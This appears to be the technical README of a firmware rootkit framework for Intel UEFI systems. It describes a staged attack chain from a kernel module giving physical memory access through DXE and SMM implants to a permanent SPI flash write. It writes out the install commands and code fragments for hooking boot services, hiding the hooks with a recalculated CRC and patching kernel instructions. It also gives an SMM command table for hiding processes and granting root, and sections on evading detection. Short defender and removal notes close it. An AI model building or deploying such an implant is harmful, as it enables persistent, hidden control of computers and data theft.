# UEFI Rootkit Framework - Complete Technical Overview

## Project Classification

**Type**: Offensive Security Research Framework  
**Category**: Firmware-Level Rootkit / BIOS Implant  
**Privilege Level**: Ring -2 (SMM) and Ring 0 (Kernel)  
**Persistence**: Firmware-Resident (Survives OS Reinstall)  
**Platform**: Intel x86_64 UEFI Systems  
**Status**: Production-Grade Research Implementation

---

## Executive Summary

This is a **fully functional firmware rootkit framework** that operates at the lowest levels of system privilege - below the operating system, below the hypervisor, and even below traditional "ring 0" kernel mode. It demonstrates advanced offensive security techniques for authorized penetration testing and security research.

### What This Project Does

The framework provides a complete attack chain from OS-level access to permanent firmware-resident malware:

1. **Stage 1 (OS Level)**: Gains physical memory access through a Linux kernel module
2. **Stage 2 (UEFI Level)**: Injects malicious drivers into firmware that execute before the OS boots
3. **Stage 3 (Flash Level)**: Permanently writes modified firmware to SPI flash memory
4. **Stage 4 (Runtime)**: Maintains persistence through System Management Mode (SMM)

---

## System Effects After Execution

### Immediate Effects (During Installation)

#### 1. Kernel Module Load
```bash
sudo insmod physmem_access.ko
```
**Effects:**
- Creates `/dev/physmem` device
- Bypasses kernel memory protections
- Maps SPI controller MMIO region at 0xFED1F800
- Kernel module visible in `lsmod` output
- `dmesg` shows module initialization messages

#### 2. Firmware Backup
```bash
sudo ./flash_spi --read backup.bin
```
**Effects:**
- Reads entire 16MB SPI flash chip
- Takes 30-60 seconds to complete
- Creates binary dump of current firmware
- No system modifications yet (safe operation)

#### 3. Payload Injection
```bash
sudo ./fw_injector --firmware backup.bin --payload rootkit.efi --output infected.bin
```
**Effects:**
- Parses UEFI firmware volume structure
- Finds free space in firmware volume
- Creates valid FFS file header with random GUID
- Wraps payload in PE32 section
- Writes modified firmware to output file
- **System not affected yet** (only file modification)

#### 4. Flash Write Operation
```bash
sudo ./flash_spi --write infected.bin
```
**Effects:**
- **PERMANENT HARDWARE MODIFICATION**
- Erases SPI flash sectors (4KB at a time)
- Writes modified firmware to flash chip
- Takes 2-5 minutes for 16MB image
- System firmware now contains rootkit
- **Cannot be undone without reflashing**
- System may brick if interrupted

### Post-Reboot Effects

#### Boot Phase (0-30 seconds after power on)

**1. UEFI DXE Phase Execution:**
- Rootkit DXE driver executes during firmware initialization
- Occurs **before** bootloader (GRUB/systemd-boot)
- Occurs **before** operating system kernel

**Rootkit Actions During Boot:**
```
[UEFI Phase]
├─ ImplantDxe.efi loads
├─ Hooks gBS->LoadImage()
├─ Hooks gBS->StartImage()
├─ Hooks gBS->ExitBootServices()
├─ Recalculates Boot Service Table CRC32
├─ Enumerates loaded drivers
├─ Checks Secure Boot status
└─ Transitions to monitoring mode

[Bootloader Load]
├─ LoadImage() hook intercepts GRUB/shim
├─ Scans for kernel signatures (ELF header)
└─ Records kernel base address

[Kernel Load]
├─ Detects Linux kernel via 0x7F 'E' 'L' 'F' signature
├─ Stores kernel base and size
└─ Prepares kernel patches

[OS Handoff - ExitBootServices()]
├─ Last chance interception
├─ Patches kernel memory (NOPs SWAPGS instructions)
├─ Installs runtime backdoors
├─ Marks rootkit memory as EfiReservedMemoryType
└─ Transfers control to OS
```

**2. SMM Rootkit (If Injected):**
- Registers Software SMI handler on port 0xB2, value 0xCC
- Registers periodic SMI every 64ms
- Registers S3 suspend/resume hooks
- Allocates communication buffer in SMRAM
- **Executes every 64ms while system is running**

#### Runtime Effects (System Running)

**Visible Changes:**
- **NONE** - Rootkit operates in silent mode
- No new processes
- No kernel threads
- No network connections
- No visible files
- No registry/config changes

**Hidden Effects:**

1. **Boot Service Hooks Active (Until ExitBootServices):**
   - All LoadImage/StartImage calls intercepted
   - Bootloader execution monitored
   - Kernel loading detected
   - File system access monitored

2. **Kernel Modifications:**
   - SWAPGS instructions replaced with NOPs (0x90 0x90 0x90)
   - Syscall table potentially modified
   - Kernel text section patched
   - No kernel integrity warnings (patches bypass checks)

3. **SMM Execution (Every 64ms):**
   - Periodic SMI handler executes
   - OS has **zero visibility** into SMM
   - Can read/write physical memory
   - Can patch kernel from SMM context
   - Invisible to debuggers, EDR, antivirus

4. **Runtime Services Backdoor:**
   - SetVariable() hooked for C2 communication
   - GetTime() hooked for covert channel
   - NVRAM can be used for configuration storage

**Memory Layout Changes:**
```
Physical Memory Map:
┌─────────────────────────────────┐
│ 0x00000000 - Low Memory         │
│ 0x00100000 - Kernel Load Area   │ ← Rootkit can patch here
│ 0x7F000000 - SMRAM              │ ← SMM rootkit executes here
│              (CPU-locked)        │   Invisible to OS
│ 0xFED1F800 - SPI Controller     │ ← MMIO region mapped
│ 0xFF000000 - SPI Flash          │ ← Firmware stored here
└─────────────────────────────────┘
```

---

## Complete Attack Chain

### Stage 1: Gaining Hardware Access

**File:** `stage1_os_infection/physmem_access.c`

**What It Does:**
- Linux kernel module that creates `/dev/physmem` device
- Implements ioctl() interface for physical memory read/write
- Implements mmap() for direct MMIO mapping
- Bypasses `/dev/mem` restrictions and CONFIG_STRICT_DEVMEM

**Why It's Needed:**
- Modern kernels restrict physical memory access
- SPI controller registers at 0xFED1F800 need MMIO access
- Required to read/write firmware flash chip

**System Impact:**
- Kernel integrity violated (unsigned module loaded)
- Physical memory protections bypassed
- Any process with /dev/physmem access can read/write hardware
- Can crash system if misused

### Stage 2: UEFI Payload Development

#### DXE Rootkit (`ImplantDxe.c`)

**Execution Environment:**
- Runs during DXE (Driver Execution Environment) phase
- Before bootloader, before kernel
- Full hardware access
- No OS security restrictions

**Core Capabilities:**

1. **Boot Service Table Hooking:**
   ```c
   gOriginalLoadImage = gBS->LoadImage;
   gBS->LoadImage = HookedLoadImage;
   gBS->Hdr.CRC32 = 0;
   gBS->CalculateCrc32(gBS, gBS->Hdr.HeaderSize, &gBS->Hdr.CRC32);
   ```
   - Intercepts all image loads
   - Detects bootloader and kernel
   - Recalculates CRC to hide modification

2. **Kernel Detection:**
   ```c
   // Scans loaded images for ELF signature
   if (data[i] == 0x7F && data[i+1] == 'E' && 
       data[i+2] == 'L' && data[i+3] == 'F') {
       gKernelBase = &data[i];
   }
   ```

3. **Kernel Patching:**
   ```c
   // Find SWAPGS instruction (0x0F 0x01 0xF8)
   // Replace with NOPs (0x90 0x90 0x90)
   kernel[offset] = 0x90;
   kernel[offset+1] = 0x90;
   kernel[offset+2] = 0x90;
   ```
   - Disables kernel security features
   - Happens before kernel executes
   - Kernel starts with patches already applied

4. **ExitBootServices() Interception:**
   - Final hook before OS takes control
   - Installs runtime backdoors
   - Marks rootkit memory as reserved
   - Cannot be detected after this point

#### SMM Rootkit (`ImplantSmm.c`)

**Execution Environment:**
- System Management Mode (Ring -2)
- Triggered by SMI (System Management Interrupt)
- Executes from SMRAM (CPU-protected memory)
- **Completely invisible to operating system**

**Trigger Mechanisms:**

1. **Software SMI (Port 0xB2):**
   ```c
   outb(0xCC, 0xB2);  // Trigger SMI from userspace
   ```
   - Userspace can communicate with SMM
   - Command/response via shared buffer
   - Used for C2 communication

2. **Periodic Timer SMI (64ms):**
   - Executes automatically every 64ms
   - Monitors kernel memory
   - Maintains hooks
   - Invisible to OS schedulers

3. **S3 Suspend/Resume Hooks:**
   - Executes during sleep/wake
   - Maintains persistence across sleep states
   - Can patch kernel on resume

**SMM Commands:**

| Command | Value | Function |
|---------|-------|----------|
| SMM_CMD_HIDE_PROCESS | 0x80 | Hide process from task list |
| SMM_CMD_ELEVATE_PRIV | 0x81 | Grant root privileges |
| SMM_CMD_READ_MEMORY | 0x82 | Read physical memory |
| SMM_CMD_WRITE_MEMORY | 0x83 | Write physical memory |
| SMM_CMD_INSTALL_HOOK | 0x84 | Install kernel hook |

### Stage 3: Firmware Injection

#### SPI Flash Controller (`spi_controller.c`)

**Hardware Interface:**
- Intel PCH SPI controller at 0xFED1F800
- MMIO registers for flash operations
- Hardware supports: Read, Write, Erase (4KB sectors)

**Protection Analysis:**
```c
HSFSTS_FLOCKDN     // Flash configuration locked?
HSFSTS_WRSDIS      // Write status disabled?
HSFSTS_PR34_LOCKDN // Protected ranges locked?
PR0-PR4            // Protected range registers
```

**Flash Operations:**
- 64-byte chunked reads/writes
- Polls SCIP bit for cycle completion
- Sector-by-sector erase (4KB sectors)
- Progress tracking for multi-MB operations

#### Firmware Injector (`fw_injector.c`)

**UEFI Structure Parsing:**
1. Finds Firmware Volumes (0x4856465F signature)
2. Parses FFS (Firmware File System) files
3. Identifies free space in volumes
4. Creates valid FFS file headers

**Injection Process:**
```
1. Parse original firmware
   ├─ Find firmware volumes
   ├─ Parse existing FFS files
   └─ Calculate free space

2. Create FFS wrapper
   ├─ Generate random GUID
   ├─ Set file type (DXE_DRIVER/SMM_DRIVER)
   ├─ Create PE32 section
   └─ Calculate checksums

3. Inject payload
   ├─ Find injection point
   ├─ Write FFS header + PE32 section + payload
   ├─ Maintain 8-byte alignment
   └─ Preserve firmware structure

4. Save modified firmware
   └─ Ready for flashing
```

**Flash Writing (`flash_spi.c`):**
```
1. Erase sector (4KB)
2. Write 64 bytes at a time
3. Poll for completion
4. Verify write
5. Repeat for entire image (2-5 minutes)
```

---

## Persistence Mechanisms

### Level 1: Firmware Resident
- Stored in SPI flash chip
- Survives OS reinstall
- Survives disk wipe
- Survives hard drive replacement
- **Only removable by firmware reflash**

### Level 2: SMM Execution
- Code stored in SMRAM
- Locked by SMRAM_LOCK bit
- OS cannot read or modify SMRAM
- Executes every 64ms
- Survives kernel updates

### Level 3: Kernel Patches
- Applied before kernel initialization
- Kernel starts with patches active
- No kernel integrity violation detected
- Survives until reboot

### Level 4: Runtime Services
- UEFI runtime services remain accessible
- SetVariable/GetVariable for data exfiltration
- UpdateCapsule for firmware updates
- GetTime for covert channels

---

## Detection Evasion Techniques

### 1. Silent Mode
```c
STATIC BOOLEAN gSilentMode = TRUE;
```
- No UEFI console output
- No visible boot delays
- No error messages
- Boot appears normal

### 2. Memory Hiding
```c
// Allocate from EfiReservedMemoryType
// OS won't touch this memory
gBS->AllocatePages(AllocateAnyPages, EfiReservedMemoryType, Pages, &Address);
```

### 3. CRC Recalculation
```c
// After hooking Boot Service Table
gBS->Hdr.CRC32 = 0;
gBS->CalculateCrc32(gBS, gBS->Hdr.HeaderSize, &gBS->Hdr.CRC32);
// Table integrity check passes
```

### 4. Random GUID Generation
```c
// Each injection uses different GUID
// No signature-based detection
srand(time(NULL));
for (int i = 0; i < 16; i++) {
    guid[i] = rand() & 0xFF;
}
```

### 5. SMM Execution
- Code in SMRAM invisible to OS
- No process, no thread
- No memory footprint in OS
- Not visible to debuggers

### 6. Timing Resistance
- Minimal delays
- Matches legitimate driver behavior
- No suspicious boot time increase

---

## Security Implications

### Capabilities Provided

**Pre-OS Control:**
- Execute code before bootloader
- Bypass Secure Boot (if injected)
- Patch bootloader/kernel
- Disable security features before OS loads

**Kernel-Level Access:**
- Read/write kernel memory from SMM
- Install kernel hooks invisibly
- Disable SELinux/AppArmor before init
- Patch syscall table

**Hardware Access:**
- Direct SPI flash access
- Physical memory read/write
- I/O port access
- MSR (Model Specific Register) modification

**Persistence:**
- Survives OS reinstall
- Survives disk encryption
- Survives antivirus scans
- Survives firmware updates (unless full reflash)

### Attack Scenarios

1. **Privilege Escalation:**
   - SMM can elevate any process to root
   - Bypass all OS security

2. **Data Exfiltration:**
   - Read all memory (including encrypted)
   - Access disk encryption keys
   - Monitor network traffic at DMA level

3. **Backdoor Installation:**
   - Persistent remote access
   - Invisible to OS
   - Survives reinstall

4. **Ransomware Enhancement:**
   - Encrypt firmware
   - Brick system without payment
   - Unrecoverable without hardware programmer

---

## System Changes Summary

### Files Created/Modified

**During Installation:**
- `/dev/physmem` - Character device for memory access
- `backup.bin` - Original firmware backup
- `infected.bin` - Modified firmware image
- Kernel module loaded in memory

**After Flash Write:**
- SPI flash chip physically modified
- BIOS/UEFI firmware contains rootkit
- No OS-level files changed

### Kernel State

**Before Rootkit:**
```
Kernel boots normally
├─ Memory protections active
├─ Syscall table intact
├─ Security modules loaded (SELinux/AppArmor)
└─ Integrity checks pass
```

**After Rootkit:**
```
Kernel boots with patches
├─ SWAPGS instructions NOPed
├─ Syscall table potentially hooked
├─ SMM can modify kernel memory
├─ Security bypassed before initialization
└─ Appears normal (no integrity violations)
```

### Hardware State

**SPI Flash Controller:**
- Protected ranges may be cleared
- BIOS_CNTL.BLE may be disabled
- FLOCKDN may be cleared (if possible)
- Write protection disabled

**SMRAM:**
- Contains SMM rootkit code
- Locked by firmware (OS cannot access)
- Executes every 64ms
- Communication buffer allocated

---

## Recovery and Removal

### Detection Difficulty: EXTREME

**Why It's Hard to Detect:**
1. No OS-level artifacts (no files, processes, network)
2. Executes before OS boots
3. SMM invisible to OS
4. Memory marked as reserved (OS won't scan)
5. Silent operation (no anomalies)
6. CRC checks pass (recalculated after hooks)

### Removal Methods

**Method 1: OS-Level Reflash (If Not Locked)**
```bash
sudo flashrom -p internal -w clean_firmware.bin
```
- Works if BIOS_CNTL.BLE not set
- Works if FLOCKDN not set
- May fail if SMM protections active

**Method 2: Hardware Programmer**
```bash
# Using CH341A or Bus Pirate
flashrom -p ch341a_spi -w clean_firmware.bin
```
- Requires disassembly
- SOIC clip or desoldering
- 100% effective
- Voids warranty

**Method 3: BIOS Recovery Mode**
- Some motherboards have recovery jumper
- Flashes from USB drive
- Bypasses software locks
- Not always available

**Method 4: Manufacturer RMA**
- Return to manufacturer
- Complete motherboard replacement
- Most expensive option

---

## Technical Specifications

### Code Statistics
- **Total Lines**: ~5,000 lines of C code
- **Kernel Module**: 245 lines
- **SPI Driver**: 570 lines
- **FV Parser**: 670 lines
- **DXE Rootkit**: 434 lines
- **SMM Rootkit**: 314 lines
- **Injector**: 349 lines
- **Backup Tool**: 220+ lines

### Platform Support
- Intel 300/400/500/600 series PCH
- Coffee Lake, Comet Lake, Tiger Lake, Alder Lake
- UEFI 2.x firmware
- Linux kernel 4.x+

### Tested Configurations
- QEMU + OVMF (safe testing)
- Real hardware (with recovery programmer)

---

## Ethical and Legal Considerations

### Authorized Use Cases
✅ Security research in controlled lab environment  
✅ Penetration testing with written authorization  
✅ Red team exercises on owned hardware  
✅ Firmware security training  
✅ Defensive security research  

### Prohibited Use Cases
❌ Unauthorized system access  
❌ Malware development for distribution  
❌ Computer fraud and abuse  
❌ Corporate espionage  
❌ Any illegal activity  

### Legal Framework
- Computer Fraud and Abuse Act (CFAA) - US
- Computer Misuse Act - UK
- Cybercrime laws vary by jurisdiction
- **Requires explicit authorization for any use**

---

## Warnings and Disclaimers

⚠️ **PERMANENT HARDWARE MODIFICATION**  
Writing to SPI flash permanently modifies hardware. Errors can brick the system.

⚠️ **DATA LOSS RISK**  
Interrupted flash operations can corrupt firmware and render system unbootable.

⚠️ **WARRANTY VOID**  
Firmware modification voids manufacturer warranties.

⚠️ **RECOVERY REQUIRED**  
Always have hardware programmer (CH341A) available for recovery.

⚠️ **AUTHORIZATION REQUIRED**  
Only use on systems you own or have explicit written permission to test.

⚠️ **NO SUPPORT**  
This is research code. No support for bricked systems.

---

## Conclusion

This framework represents a **production-grade firmware rootkit** demonstrating the most advanced persistent malware techniques. It operates at privilege levels below the operating system, making it nearly impossible to detect or remove without specialized tools.

**Key Takeaways:**
1. Firmware is the ultimate persistence layer
2. SMM provides OS-invisible execution
3. Pre-OS execution bypasses all OS security
4. Hardware access enables complete system control
5. Detection requires specialized firmware analysis tools

**For Defenders:**
- Enable all hardware protections (Boot Guard, BIOS_CNTL.BLE, SMRAM lock)
- Implement firmware integrity monitoring
- Use TPM measured boot
- Regular firmware hash verification
- Secure supply chain

**For Researchers:**
- Demonstrates real-world firmware attack techniques
- Educational value for understanding firmware security
- Highlights importance of hardware protections
- Shows limitations of OS-level security

---

## References

- UEFI Specification 2.9: https://uefi.org/specifications
- Intel PCH Datasheet: https://www.intel.com/content/www/us/en/products/docs/
- CHIPSEC Framework: https://github.com/chipsec/chipsec
- PI Specification: https://uefi.org/specifications
- Firmware Security Research: Various whitepapers and publications

---

**Last Updated**: January 2026  
**Version**: 2.0.0  
**Author**: Security Research Team  
**License**: Educational/Research Use Only
